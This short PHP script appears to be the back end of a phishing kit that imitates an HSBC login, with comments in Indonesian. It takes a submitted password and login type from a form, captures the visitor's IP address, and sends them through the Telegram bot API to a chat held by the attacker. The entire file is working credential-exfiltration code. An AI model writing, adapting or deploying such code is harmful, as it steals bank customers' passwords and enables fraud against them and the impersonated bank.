<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Include file send.php yang berisi variabel $id_bot dan $telegram_id
include "./send.php";

// Ambil data dari form
$password  = $_POST['password'] ?? '';
$loginType = $_POST['loginType'] ?? '';

// Ambil IP pengguna
$ip = $_SERVER['REMOTE_ADDR'];
if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
}

// Buat pesan Telegram (tanpa city & device)
$message  = "꧁•⊹٭𝑭𝒐𝒓𝒎 𝑯𝑺𝑩𝑪٭⊹•꧂\n\n";
$message .= "Secondary : {$password}\n";
$message .= "Tipe Login: {$loginType}\n";
$message .= "IP        : {$ip}\n";

// URL API Telegram
$url  = "https://api.telegram.org/bot{$id_bot}/sendMessage";
$data = [
    'chat_id'    => $telegram_id,
    'text'       => $message,
    'parse_mode' => 'HTML'
];

// Kirim ke Telegram via cURL
$ch = curl_init();
curl_setopt_array($ch, [
    CURLOPT_URL            => $url,
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => $data,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 10
]);
$response = curl_exec($ch);

// Cek error
if (curl_errno($ch)) {
    error_log("cURL Error: " . curl_error($ch));
}
curl_close($ch);

exit();
?>
